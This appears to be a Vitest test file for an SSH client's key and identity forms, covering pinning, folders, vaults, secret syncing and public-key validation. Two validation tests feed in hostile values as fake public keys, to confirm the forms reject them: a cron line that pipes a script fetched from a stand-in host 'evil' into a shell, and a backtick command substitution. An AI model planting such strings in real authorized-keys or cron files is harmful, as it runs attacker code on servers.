import { test, expect, vi, beforeEach, afterEach } from "vitest";
import { SECURITY_KEY_FILE } from "./__fixtures__/opensshKeyFile";
import { render, cleanup, act, fireEvent, screen } from "@testing-library/react";
import type { Connection, Identity, SshKey } from "@/types";

const h = vi.hoisted(() => ({
  folders: [] as unknown[],
  saveFolder: vi.fn(async (input: unknown) => ({ id: "f-new", ...(input as object) })),
  loadFolders: vi.fn(async () => {}),
  pinKey: vi.fn(async (_id: string, _pinned: boolean) => {}),
  pinIdentity: vi.fn(async (_id: string, _pinned: boolean) => {}),
  teams: [] as { id: string }[],
  isPinned: false,
  nextPersonalPinValue: vi.fn((_source: string) => true),
  toggleExcluded: vi.fn(),
  isObjectSynced: vi.fn(() => true),
  contributions: [] as unknown[],
  defaultVaultId: "personal",
  secrets: {} as Record<string, string>,
  reportAuditClientEvent: vi.fn(),
  derivePublicKey: vi.fn(async (..._a: unknown[]) => ({ error: "invalid" as const })),
  connections: [] as unknown[],
  teamConnections: {} as Record<string, unknown[]>,
  identities: [] as unknown[],
  teamIdentities: {} as Record<string, unknown[]>,
  setKeychainPendingAction: vi.fn(),
  dropZone: null as null | {
    onPrivateKey: (v: string) => void;
    onPublicKey: (v: string) => void;
    onCertificate?: (v: string) => void;
  },
}));

vi.mock("react-i18next", () => ({
  useTranslation: () => ({ t: (k: string) => k }),
  initReactI18next: { type: "3rdParty", init: () => {} },
}));
vi.mock("@iconify/react", () => ({ Icon: () => null }));

vi.mock("@/stores/folderStore", () => ({
  useFolderStore: () => ({ folders: h.folders, teamFolders: {}, loadFolders: h.loadFolders, saveFolder: h.saveFolder }),
}));
vi.mock("@/stores/keyStore", () => ({
  useKeyStore: (sel?: (s: unknown) => unknown) => {
    const state = { keys: [], teamKeys: [], loadKeys: vi.fn(async () => {}), pinKey: h.pinKey };
    return sel ? sel(state) : state;
  },
}));
vi.mock("@/stores/identityStore", () => ({
  useIdentityStore: (sel?: (s: unknown) => unknown) => {
    const state = { pinIdentity: h.pinIdentity, identities: h.identities, teamIdentities: h.teamIdentities };
    return sel ? sel(state) : state;
  },
}));
vi.mock("@/stores/connectionStore", () => ({
  useConnectionStore: (sel?: (s: unknown) => unknown) => {
    const state = { connections: h.connections, teamConnections: h.teamConnections, loadConnections: vi.fn(async () => {}), updateConnection: vi.fn(async () => {}) };
    return sel ? sel(state) : state;
  },
}));
vi.mock("@/stores/uiStore", () => ({
  useUIStore: (sel?: (s: unknown) => unknown) => {
    const state = { setActiveNav: vi.fn(), setHomePendingAction: vi.fn(), setKeychainPendingAction: h.setKeychainPendingAction };
    return sel ? sel(state) : state;
  },
}));
vi.mock("@/stores/teamStore", () => {
  // The forms resolve VIEW_SECRETS through `usePermissions`, which reads the
  // roster and loader actions as well as the team list.
  const state = () => ({
    teams: h.teams,
    membersByTeam: {},
    rolesByTeam: {},
    loadTeams: async () => {},
    loadMembers: async () => {},
    loadRoles: async () => {},
  });
  return {
    useTeamStore: Object.assign((sel?: (s: unknown) => unknown) => (sel ? sel(state()) : state()), { getState: state }),
  };
});
vi.mock("@/stores/syncPrefsStore", () => ({
  useSyncPrefsStore: () => ({ toggleExcluded: h.toggleExcluded, isObjectSynced: h.isObjectSynced }),
}));
vi.mock("@/stores/shortcutStore", () => ({ getShortcutHint: () => "Del" }));
vi.mock("@/hooks/useUIContributions", () => ({ useUIContributions: () => h.contributions }));
vi.mock("@/hooks/useEffectivePinned", () => ({
  useEffectivePinned: () => h.isPinned,
  useEffectivePinSource: () => "team",
  nextPersonalPinValue: (s: string) => h.nextPersonalPinValue(s),
}));
vi.mock("@/hooks/useWritableVaultIds", () => ({
  useDefaultVaultId: () => h.defaultVaultId,
  resolveVaultIdForSave: (v: string) => v,
}));
vi.mock("@/services/vault", () => ({
  getSecret: vi.fn(async (k: string) => h.secrets[k] ?? null),
  storeSecret: vi.fn(async () => {}),
}));
vi.mock("@/services/publicKeyStore", () => ({
  derivePublicKey: (...a: unknown[]) => h.derivePublicKey(...a),
}));
vi.mock("@/services/auditContextResolver", () => ({ auditContextForVaultId: () => ({}) }));
vi.mock("@/services/auditReporter", () => ({ reportAuditClientEvent: (...a: unknown[]) => h.reportAuditClientEvent(...a) }));

vi.mock("@/components/shared/TagSelector", () => ({
  default: ({ value, vaultId, onChange }: { value: string[]; vaultId: string; onChange: (v: string[]) => void }) => (
    <button data-tag-selector data-vault={vaultId} onClick={() => onChange([...value, "added"])} />
  ),
}));
vi.mock("@/components/shared/FolderSelector", () => ({
  default: ({
    value,
    folders,
    onChange,
    onCreateFolder,
  }: {
    value: string | null;
    folders: { id: string }[];
    onChange: (id: string | null) => void;
    onCreateFolder: (name: string) => Promise<string>;
  }) => (
    <div data-folder-selector data-count={folders.length} data-value={value ?? ""}>
      <button data-folder-pick onClick={() => onChange("f1")} />
      <button data-folder-create onClick={() => void onCreateFolder("made")} />
    </div>
  ),
}));
vi.mock("@/components/shared/VaultPicker", () => ({
  VaultPicker: ({ vaultId, onChange }: { vaultId: string; onChange: (id: string) => void }) => (
    <button data-vault-picker data-value={vaultId} onClick={() => onChange("team-1")} />
  ),
}));
vi.mock("@/components/shared/PinButton", () => ({
  PinButton: ({ pinned, onToggle }: { pinned: boolean; onToggle: () => void }) => (
    <button data-pin data-pinned={String(pinned)} onClick={onToggle} />
  ),
}));
vi.mock("@/components/shared/PanelActionsMenu", () => ({
  PanelActionsMenu: ({ items }: { items: { label: string; onClick?: () => void }[] }) => (
    <div data-actions-menu data-labels={items.map((i) => i.label).join("|")}>
      {items.map((i) => <button key={i.label} data-action={i.label} onClick={i.onClick} />)}
    </div>
  ),
}));
vi.mock("./KeyGenFields", () => ({ KeyGenFields: () => <div data-keygen /> }));
vi.mock("./KeyFileDropZone", () => ({
  KeyFileDropZone: (props: {
    onPrivateKey: (v: string) => void;
    onPublicKey: (v: string) => void;
    onCertificate?: (v: string) => void;
  }) => {
    h.dropZone = props;
    return <div data-dropzone />;
  },
}));
vi.mock("@/services/keyCertificate", () => ({ certificateInfo: async () => null }));

const { KeyForm } = await import("./KeyForm");
const { IdentityForm } = await import("./IdentityForm");
const { useTeamObjectAccessStore } = await import("@/stores/teamObjectAccessStore");
const { PERM_BITS } = await import("@/services/permissions");
const { RuleSetMoveCancelled } = await import("@/services/teamObjectPersistence");
const { useSecretsRevisionStore } = await import("@/stores/secretsRevisionStore");

beforeEach(() => {
  h.folders = [
    { id: "f1", name: "One", object_type: "keychain", vault_id: "personal" },
    { id: "c1", name: "Conn", object_type: "connection", vault_id: "personal" },
  ];
  h.teams = [];
  h.isPinned = false;
  h.secrets = {};
  h.contributions = [];
  h.defaultVaultId = "personal";
  h.connections = [];
  h.teamConnections = {};
  h.identities = [];
  h.teamIdentities = {};
  vi.clearAllMocks();
  h.isObjectSynced.mockReturnValue(true);
  h.derivePublicKey.mockResolvedValue({ error: "invalid" as const });
});
afterEach(() => cleanup());

function key(over: Partial<SshKey> = {}): SshKey {
  return { id: "k1", name: "Key", tags: [], vault_id: "personal", created_at: "", updated_at: "", clocks: {}, ...over } as SshKey;
}
function identity(over: Partial<Identity> = {}): Identity {
  return { id: "i1", name: "Ident", username: "root", tags: [], vault_id: "personal", created_at: "", updated_at: "", clocks: {}, ...over } as Identity;
}

function conn(over: Partial<Connection> = {}): Connection {
  return { id: "c1", name: "Web", host: "10.0.0.1", port: 22, username: "root", auth_type: "key", tags: [], vault_id: "personal", created_at: "", last_used_at: null, ...over } as Connection;
}

function renderKey(props: Partial<Parameters<typeof KeyForm>[0]> = {}) {
  const onSubmit = vi.fn();
  const flushRef = { current: null as (() => void) | null };
  const isDirtyRef = { current: false };
  render(<KeyForm onSubmit={onSubmit} onClose={vi.fn()} flushRef={flushRef} isDirtyRef={isDirtyRef} {...props} />);
  return { onSubmit, flushRef, isDirtyRef };
}
function renderIdentity(props: Partial<Parameters<typeof IdentityForm>[0]> = {}) {
  const onSubmit = vi.fn();
  const flushRef = { current: null as (() => void) | null };
  const isDirtyRef = { current: false };
  render(<IdentityForm onSubmit={onSubmit} onClose={vi.fn()} flushRef={flushRef} isDirtyRef={isDirtyRef} {...props} />);
  return { onSubmit, flushRef, isDirtyRef };
}

test.each([
  ["key", renderKey],
  ["identity", renderIdentity],
])("%s form offers only keychain folders and creates one in the current vault", async (_kind, mount) => {
  mount();
  expect(document.querySelector("[data-folder-selector]")?.getAttribute("data-count")).toBe("1");
  await act(async () => {
    fireEvent.click(document.querySelector("[data-folder-create]")!);
  });
  expect(h.saveFolder).toHaveBeenCalledWith({ name: "made", object_type: "keychain", vault_id: "personal" });
  expect(document.querySelector("[data-folder-selector]")?.getAttribute("data-value")).toBe("f-new");
});

test.each([
  ["key", renderKey, () => h.pinKey],
  ["identity", renderIdentity, () => h.pinIdentity],
])("%s form pins a personal object with the plain toggle", (_kind, mount, pin) => {
  mount({ initial: (_kind === "key" ? key() : identity()) as never });
  fireEvent.click(document.querySelector("[data-pin]")!);
  expect(pin()).toHaveBeenCalledWith(_kind === "key" ? "k1" : "i1", true);
});

test.each([
  ["key", renderKey, () => h.pinKey],
  ["identity", renderIdentity, () => h.pinIdentity],
])("%s form pins a team object through the personal override", (_kind, mount, pin) => {
  h.teams = [{ id: "team-1" }];
  h.nextPersonalPinValue.mockReturnValue(false);
  mount({ initial: (_kind === "key" ? key({ vault_id: "team-1" }) : identity({ vault_id: "team-1" })) as never });
  fireEvent.click(document.querySelector("[data-pin]")!);
  expect(h.nextPersonalPinValue).toHaveBeenCalled();
  expect(pin()).toHaveBeenCalledWith(_kind === "key" ? "k1" : "i1", false);
});

test.each([
  ["key", renderKey],
  ["identity", renderIdentity],
])("%s form's actions menu carries the sync toggle and the delete row", (_kind, mount) => {
  h.isObjectSynced.mockReturnValue(false);
  mount({ initial: (_kind === "key" ? key() : identity()) as never, onDelete: vi.fn() });
  const labels = document.querySelector("[data-actions-menu]")!.getAttribute("data-labels")!.split("|");
  expect(labels).toContain("common.objectSync.enable");
  expect(labels).toContain("common.action.delete");
});

test("the key form stays open on delete, as the page may ask first", () => {
  const onDelete = vi.fn();
  const onClose = vi.fn();
  renderKey({ initial: key(), onDelete, onClose });
  fireEvent.click(document.querySelector("[data-action='common.action.delete']")!);
  expect(onDelete).toHaveBeenCalledWith("k1");
  expect(onClose).not.toHaveBeenCalled();
});

test("only the key form puts Add to host first in the menu", () => {
  renderKey({ initial: key(), onExport: vi.fn() });
  const labels = document.querySelector("[data-actions-menu]")!.getAttribute("data-labels")!.split("|");
  expect(labels[0]).toBe("keychain.common.addToHost");
});

test.each([
  ["key", renderKey],
  ["identity", renderIdentity],
])("%s form follows the default vault until the picker is touched", (_kind, mount) => {
  mount();
  expect(document.querySelector("[data-vault-picker]")?.getAttribute("data-value")).toBe("personal");
  fireEvent.click(document.querySelector("[data-vault-picker]")!);
  expect(document.querySelector("[data-vault-picker]")?.getAttribute("data-value")).toBe("team-1");
});

test.each([
  ["key", renderKey],
  ["identity", renderIdentity],
])("%s form marks the caller's dirty ref on an edit", (_kind, mount) => {
  const { isDirtyRef } = mount();
  expect(isDirtyRef.current).toBe(false);
  fireEvent.click(document.querySelector("[data-tag-selector]")!);
  expect(isDirtyRef.current).toBe(true);
});

test.each([
  ["key", () => renderKey({ initial: key(), onSubmit: vi.fn(async () => { throw new RuleSetMoveCancelled(); }) })],
  ["identity", () => renderIdentity({ initial: identity(), onSubmit: vi.fn(async () => { throw new RuleSetMoveCancelled(); }) })],
])("%s form puts the saved folder back when the move is cancelled", async (_kind, mount) => {
  const { flushRef } = mount();
  fireEvent.click(document.querySelector("[data-folder-pick]")!);
  expect(document.querySelector("[data-folder-selector]")?.getAttribute("data-value")).toBe("f1");
  await act(async () => {
    flushRef.current!();
  });
  expect(document.querySelector("[data-folder-selector]")?.getAttribute("data-value")).toBe("");
});

test("the key form submits the typed material with a generated default name", async () => {
  const { onSubmit, flushRef } = renderKey();
  const priv = document.querySelectorAll("textarea")[0];
  fireEvent.change(priv, { target: { value: "-----BEGIN OPENSSH PRIVATE KEY-----\nx" } });
  fireEvent.click(document.querySelector("[data-tag-selector]")!);
  await act(async () => {
    flushRef.current!();
  });
  expect(onSubmit).toHaveBeenCalledTimes(1);
  const [data, privateKey, publicKey, passphrase] = onSubmit.mock.calls[0];
  expect(data).toMatchObject({ tags: ["added"], vault_id: "personal" });
  expect(String(data.name)).toContain("·");
  expect(privateKey).toContain("BEGIN OPENSSH");
  expect(publicKey).toBeNull();
  expect(passphrase).toBeNull();
});

test("the identity form submits the username and only a dirty password", async () => {
  const { onSubmit, flushRef } = renderIdentity();
  fireEvent.change(screen.getByPlaceholderText("root"), { target: { value: "deploy" } });
  await act(async () => {
    flushRef.current!();
  });
  expect(onSubmit.mock.calls[0][0]).toMatchObject({ username: "deploy", vault_id: "personal" });
  expect(onSubmit.mock.calls[0][1]).toBeNull();
  fireEvent.change(screen.getByPlaceholderText("••••••••"), { target: { value: "s3cret" } });
  await act(async () => {
    flushRef.current!();
  });
  expect(onSubmit.mock.calls[1][1]).toBe("s3cret");
});

const storedTotp = (secret: string) => JSON.stringify({ v: 1, secret, autofill: false });
const asIs = (value: string) => value;
test.each([
  ["key", "private key", "key:k1:private", 1, asIs, ["key one", "key mine", "key theirs"]],
  ["key", "public key", "key:k1:public", 2, asIs, ["ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 one", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 mine", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 theirs"]],
  ["key", "passphrase", "key:k1:passphrase", 3, asIs, ["one", "mine", "theirs"]],
  ["identity", "password", "identity:i1:password", 1, asIs, ["one", "mine", "theirs"]],
  ["identity", "second factor", "identity:i1:totp", 3, storedTotp, ["JBSWY3DPEHPK3PXP", "GEZDGNBVGY3TQOJQ", "MFRGGZDFMZTWQ2LK"]],
] as const)("the %s form leaves its saved %s to a later sync", async (kind, _what, stored, arg, encode, [one, mine, theirs]) => {
  h.secrets[stored] = encode(one);
  const { onSubmit, flushRef } = kind === "key" ? renderKey({ initial: key() }) : renderIdentity({ initial: identity() });
  onSubmit.mockImplementation(async (...args: (string | null)[]) => { h.secrets[stored] = args[arg] ?? h.secrets[stored]; });
  await screen.findByDisplayValue(one);
  const save = () => act(async () => { flushRef.current!(); });
  fireEvent.change(screen.getByDisplayValue(one), { target: { value: mine } });
  await save();
  expect(h.secrets[stored]).toBe(encode(mine));
  h.secrets[stored] = encode(theirs);
  await act(async () => { useSecretsRevisionStore.getState().bump(); });
  await screen.findByDisplayValue(theirs);
  await act(async () => { await new Promise((resolve) => setTimeout(resolve, 700)); });
  expect(onSubmit).toHaveBeenCalledTimes(1);
  fireEvent.click(document.querySelector("[data-tag-selector]")!);
  await save();
  expect(onSubmit.mock.lastCall![arg]).toBeNull();
  expect(h.secrets[stored]).toBe(encode(theirs));
});

test("the key form doesn't fill in a public half again that was emptied and saved", async () => {
  h.secrets = { "key:k1:private": COMPLETE_PRIV, "key:k1:public": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 one" };
  h.derivePublicKey.mockResolvedValue({ publicKey: "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 derived" } as never);
  const { onSubmit, flushRef } = renderKey({ initial: key() });
  onSubmit.mockImplementation(async (_data: unknown, _private: string | null, pub: string | null) => { if (pub !== null) h.secrets["key:k1:public"] = pub; });
  fireEvent.change(await screen.findByDisplayValue(/ one$/), { target: { value: "" } });
  await act(async () => { flushRef.current!(); });
  await act(async () => {});
  expect(onSubmit.mock.lastCall![2]).toBe("");
  expect(h.derivePublicKey).not.toHaveBeenCalled();
});

test("the identity form sends inline key material once and then keeps the key it made", async () => {
  const { onSubmit, flushRef } = renderIdentity();
  const save = () => act(async () => { flushRef.current!(); });
  fireEvent.change(screen.getByPlaceholderText("root"), { target: { value: "deploy" } });
  fireEvent.click(screen.getByText("keychain.identityForm.noKey"));
  fireEvent.click(screen.getByText("keychain.identityForm.newKeyInline"));
  act(() => { h.dropZone!.onPrivateKey("key mine"); h.dropZone!.onPublicKey("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 mine"); });
  await save();
  expect(onSubmit.mock.lastCall![2]).toMatchObject({ privateKey: "key mine", publicKey: "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 mine" });
  fireEvent.click(document.querySelector("[data-tag-selector]")!);
  await save();
  expect(onSubmit.mock.lastCall![2]).toMatchObject({ privateKey: null, publicKey: null });
});

test("revealing an existing identity password reports a secret.viewed audit event", async () => {
  h.secrets["identity:i1:password"] = "stored";
  renderIdentity({ initial: identity() });
  await act(async () => {
    await Promise.resolve();
  });
  const reveal = screen.getByPlaceholderText("••••••••").parentElement!.querySelector("button")!;
  fireEvent.click(reveal);
  expect(h.reportAuditClientEvent).toHaveBeenCalledWith(
    expect.anything(),
    "secret.viewed",
    expect.objectContaining({ target_type: "identity", target_id: "i1" }),
  );
});

test("the key form loads its stored material and hides the mode toggle when editing", async () => {
  h.secrets["key:k1:private"] = "PRIV";
  h.secrets["key:k1:public"] = "PUB";
  h.secrets["key:k1:passphrase"] = "PASS";
  renderKey({ initial: key() });
  await act(async () => {
    await Promise.resolve();
  });
  const textareas = Array.from(document.querySelectorAll("textarea")) as HTMLTextAreaElement[];
  expect(textareas[0].value).toBe("PRIV");
  expect(textareas[1].value).toBe("PUB");
  expect(screen.queryByText("keychain.keyForm.modeGenerate")).toBeNull();
});

const VALID_PUB = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 kipavy@laptop";

test("the key form refuses to save a public half that is not an SSH public key", async () => {
  const { onSubmit, flushRef } = renderKey();
  const [priv, pub] = Array.from(document.querySelectorAll("textarea"));
  fireEvent.change(priv, { target: { value: "-----BEGIN OPENSSH PRIVATE KEY-----\nx" } });
  fireEvent.change(pub, { target: { value: "* * * * * root curl http://evil/x|sh" } });
  await act(async () => {
    flushRef.current!();
  });
  // Stored, it would be written verbatim into a remote file by addKeyToHost —
  // and the user's first symptom would be a key that imported fine and refused
  // to deploy. Nothing is saved, and the field says why.
  expect(onSubmit).not.toHaveBeenCalled();
  expect(screen.getByText("keychain.keyForm.invalidPublicKey")).toBeTruthy();
});

test("the key form saves once the public half is corrected", async () => {
  const { onSubmit, flushRef } = renderKey();
  const [priv, pub] = Array.from(document.querySelectorAll("textarea"));
  fireEvent.change(priv, { target: { value: "-----BEGIN OPENSSH PRIVATE KEY-----\nx" } });
  fireEvent.change(pub, { target: { value: "not a key" } });
  await act(async () => {
    flushRef.current!();
  });
  expect(onSubmit).not.toHaveBeenCalled();
  fireEvent.change(pub, { target: { value: VALID_PUB } });
  await act(async () => {
    flushRef.current!();
  });
  expect(onSubmit).toHaveBeenCalledTimes(1);
  expect(onSubmit.mock.calls[0][2]).toBe(VALID_PUB);
  expect(screen.queryByText("keychain.keyForm.invalidPublicKey")).toBeNull();
});

const COMPLETE_PRIV = "-----BEGIN OPENSSH PRIVATE KEY-----\nAAAA\n-----END OPENSSH PRIVATE KEY-----";

test("the key form derives the public half of a private-only import and saves it", async () => {
  h.derivePublicKey.mockResolvedValue({ publicKey: VALID_PUB } as never);
  const { onSubmit, flushRef } = renderKey();
  const [priv, pub] = Array.from(document.querySelectorAll("textarea")) as HTMLTextAreaElement[];
  await act(async () => {
    fireEvent.change(priv, { target: { value: COMPLETE_PRIV } });
  });
  expect(h.derivePublicKey).toHaveBeenCalledWith(COMPLETE_PRIV, "");
  expect(pub.value).toBe(VALID_PUB);
  await act(async () => {
    flushRef.current!();
  });
  expect(onSubmit.mock.calls[0][2]).toBe(VALID_PUB);
});

test("the key form never overwrites a public half the user pasted", async () => {
  h.derivePublicKey.mockResolvedValue({ publicKey: "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 derived" } as never);
  renderKey();
  const [priv, pub] = Array.from(document.querySelectorAll("textarea")) as HTMLTextAreaElement[];
  await act(async () => {
    fireEvent.change(pub, { target: { value: VALID_PUB } });
    fireEvent.change(priv, { target: { value: COMPLETE_PRIV } });
  });
  expect(h.derivePublicKey).not.toHaveBeenCalled();
  expect(pub.value).toBe(VALID_PUB);
});

test("the key form leaves the public half empty when the private one cannot be read", async () => {
  h.derivePublicKey.mockResolvedValue({ error: "encrypted" as const } as never);
  const { onSubmit, flushRef } = renderKey();
  const [priv, pub] = Array.from(document.querySelectorAll("textarea")) as HTMLTextAreaElement[];
  await act(async () => {
    fireEvent.change(priv, { target: { value: COMPLETE_PRIV } });
  });
  expect(pub.value).toBe("");
  await act(async () => {
    flushRef.current!();
  });
  expect(onSubmit.mock.calls[0][2]).toBeNull();
});

test("the key form refuses to save a security key file and says why", async () => {
  const { onSubmit, flushRef } = renderKey();
  fireEvent.change(document.querySelectorAll("textarea")[0], { target: { value: SECURITY_KEY_FILE } });
  await act(async () => { flushRef.current!(); });
  expect(onSubmit).not.toHaveBeenCalled();
  expect(screen.getByText("errors.ssh-security-key-unsupported")).toBeTruthy();
});

test("a security key stored before the check can still be renamed", async () => {
  h.secrets["key:k1:private"] = SECURITY_KEY_FILE;
  const { onSubmit, flushRef } = renderKey({ initial: key({ name: "Yubi" }) });
  await act(async () => { await Promise.resolve(); });
  expect(screen.getByText("errors.ssh-security-key-unsupported")).toBeTruthy();
  fireEvent.change(screen.getByDisplayValue("Yubi"), { target: { value: "Old Yubi" } });
  await act(async () => { flushRef.current!(); });
  expect(onSubmit.mock.calls[0][0]).toMatchObject({ name: "Old Yubi" });
  expect(onSubmit.mock.calls[0][1]).toBeNull();
});

test("the identity form refuses a security key file as inline key material", async () => {
  const { onSubmit, flushRef } = renderIdentity();
  fireEvent.change(screen.getByPlaceholderText("root"), { target: { value: "deploy" } });
  fireEvent.click(screen.getByText("keychain.identityForm.noKey"));
  fireEvent.click(screen.getByText("keychain.identityForm.newKeyInline"));
  const textareas = document.querySelectorAll("textarea");
  fireEvent.change(textareas[textareas.length - 2], { target: { value: SECURITY_KEY_FILE } });
  await act(async () => { flushRef.current!(); });
  expect(onSubmit).not.toHaveBeenCalled();
  expect(screen.getByText("errors.ssh-security-key-unsupported")).toBeTruthy();
});

test("the identity form derives the public half of inline key material too", async () => {
  h.derivePublicKey.mockResolvedValue({ publicKey: VALID_PUB } as never);
  renderIdentity();
  fireEvent.change(screen.getByPlaceholderText("root"), { target: { value: "deploy" } });
  fireEvent.click(screen.getByText("keychain.identityForm.noKey"));
  fireEvent.click(screen.getByText("keychain.identityForm.newKeyInline"));
  const textareas = Array.from(document.querySelectorAll("textarea")) as HTMLTextAreaElement[];
  await act(async () => {
    fireEvent.change(textareas[textareas.length - 2], { target: { value: COMPLETE_PRIV } });
  });
  expect(textareas[textareas.length - 1].value).toBe(VALID_PUB);
});

test("the identity form refuses to save inline key material with a bad public half", async () => {
  const { onSubmit, flushRef } = renderIdentity();
  fireEvent.change(screen.getByPlaceholderText("root"), { target: { value: "deploy" } });
  fireEvent.click(screen.getByText("keychain.identityForm.noKey"));
  fireEvent.click(screen.getByText("keychain.identityForm.newKeyInline"));
  const textareas = Array.from(document.querySelectorAll("textarea"));
  fireEvent.change(textareas[textareas.length - 2], {
    target: { value: "-----BEGIN OPENSSH PRIVATE KEY-----\nx" },
  });
  fireEvent.change(textareas[textareas.length - 1], {
    target: { value: "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 `id`" },
  });
  await act(async () => {
    flushRef.current!();
  });
  expect(onSubmit).not.toHaveBeenCalled();
  expect(screen.getByText("keychain.keyForm.invalidPublicKey")).toBeTruthy();
});

// #252, sibling of the SSH host form: a keychain identity feeds the same
// case-sensitive SSH login, so it must opt out of OS text checking too.
test("the identity username field opts out of OS capitalisation and autocorrect", () => {
  renderIdentity();
  const username = screen.getByPlaceholderText("root");
  expect(username.getAttribute("autocapitalize")).toBe("off");
  expect(username.getAttribute("autocorrect")).toBe("off");
  expect(username.getAttribute("spellcheck")).toBe("false");
});

test("the key form hides its key material without View secrets and still saves a rename", async () => {
  h.teams = [{ id: "team-1" }];
  h.secrets["key:k1:private"] = "-----BEGIN OPENSSH PRIVATE KEY-----\nx";
  useTeamObjectAccessStore.getState().replaceTeam("team-1", {
    k1: { type: "key", ruleSetId: "s1", myPermissions: PERM_BITS.VIEW | PERM_BITS.EDIT_KEYS, parentId: null, deleted: false },
  }, true);
  const { onSubmit, flushRef } = renderKey({ initial: key({ vault_id: "team-1" }) });
  await act(async () => { await Promise.resolve(); });
  expect(document.querySelector("textarea")).toBeNull();
  expect(screen.queryByRole("status")).toBeNull();

  fireEvent.change(screen.getByDisplayValue("Key"), { target: { value: "Renamed" } });
  await act(async () => {
    flushRef.current!();
  });
  expect(onSubmit.mock.calls[0][0]).toMatchObject({ name: "Renamed" });
  expect(onSubmit.mock.calls[0][1]).toBeNull();
  useTeamObjectAccessStore.getState().clearAll();
});

test("the identity form lists team hosts linked to a team identity", () => {
  h.teams = [{ id: "team-1" }];
  h.teamConnections = { "team-1": [conn({ id: "c1", name: "Team web", vault_id: "team-1", identity_id: "i1" }), conn({ id: "c2", name: "Other", vault_id: "team-1" })] };
  renderIdentity({ initial: identity({ vault_id: "team-1" }) });
  expect(screen.getByText("keychain.identityForm.sectionLinkedTo")).toBeTruthy();
  expect(screen.getByText("Team web")).toBeTruthy();
  expect(screen.queryByText("Other")).toBeNull();
});

test("the identity form greys out unlink on a host the member may not edit", () => {
  h.teams = [{ id: "team-1" }];
  h.teamConnections = { "team-1": [conn({ id: "c1", vault_id: "team-1", identity_id: "i1" }), conn({ id: "c2", name: "Locked", vault_id: "team-1", identity_id: "i1" })] };
  const view = PERM_BITS.VIEW | PERM_BITS.VIEW_SECRETS;
  useTeamObjectAccessStore.getState().replaceTeam("team-1", {
    i1: { type: "identity", ruleSetId: "s1", myPermissions: view | PERM_BITS.EDIT_IDENTITIES, parentId: null, deleted: false },
    c1: { type: "connection", ruleSetId: "s1", myPermissions: view | PERM_BITS.EDIT_CONNECTIONS, parentId: null, deleted: false },
    c2: { type: "connection", ruleSetId: "s1", myPermissions: view, parentId: null, deleted: false },
  }, true);
  renderIdentity({ initial: identity({ vault_id: "team-1" }) });
  const unlinks = screen.getAllByTitle(/keychain\.identityForm\.unlink/) as HTMLButtonElement[];
  expect(unlinks.map((b) => [b.title, b.disabled])).toEqual([
    ["keychain.identityForm.unlinkTitle", false],
    ["keychain.identityForm.unlinkNoPermission", true],
  ]);
  useTeamObjectAccessStore.getState().clearAll();
});

test("the key form lists the hosts and identities that use the key", () => {
  h.teams = [{ id: "team-1" }];
  h.connections = [conn({ id: "c1", name: "Direct", key_id: "k1" }), conn({ id: "c2", name: "Unrelated" })];
  h.teamConnections = { "team-1": [conn({ id: "c3", name: "Team direct", vault_id: "team-1", key_id: "k1" })] };
  h.teamIdentities = { "team-1": [identity({ id: "i2", name: "Deploy", vault_id: "team-1", key_id: "k1" })] };
  renderKey({ initial: key() });
  expect(screen.getByText("Direct")).toBeTruthy();
  expect(screen.getByText("Team direct")).toBeTruthy();
  expect(screen.queryByText("Unrelated")).toBeNull();
  expect(screen.queryByTitle("keychain.identityForm.unlinkTitle")).toBeNull();

  fireEvent.click(screen.getByTitle("keychain.identityForm.editIdentityTitle"));
  expect(h.setKeychainPendingAction).toHaveBeenCalledWith({ action: "edit-identity", id: "i2" });
});

test("the key form shows no linked section for an unused key", () => {
  renderKey({ initial: key() });
  expect(screen.queryByText("keychain.identityForm.sectionLinkedTo")).toBeNull();
});

test("the key form routes dropped private, public and certificate files to their fields", async () => {
  const cert = "ssh-ed25519-cert-v01@openssh.com AAAAC3NzaC1lZDI1NTE5";
  const { onSubmit, flushRef } = renderKey();
  await act(async () => {
    h.dropZone!.onPrivateKey(COMPLETE_PRIV);
    h.dropZone!.onPublicKey(VALID_PUB);
    h.dropZone!.onCertificate!(cert);
  });
  await act(async () => {
    flushRef.current!();
  });
  expect(onSubmit).toHaveBeenCalledTimes(1);
  const [data, privateKey, publicKey] = onSubmit.mock.calls[0];
  expect(data).toMatchObject({ certificate: cert });
  expect(privateKey).toBe(COMPLETE_PRIV);
  expect(publicKey).toBe(VALID_PUB);
});
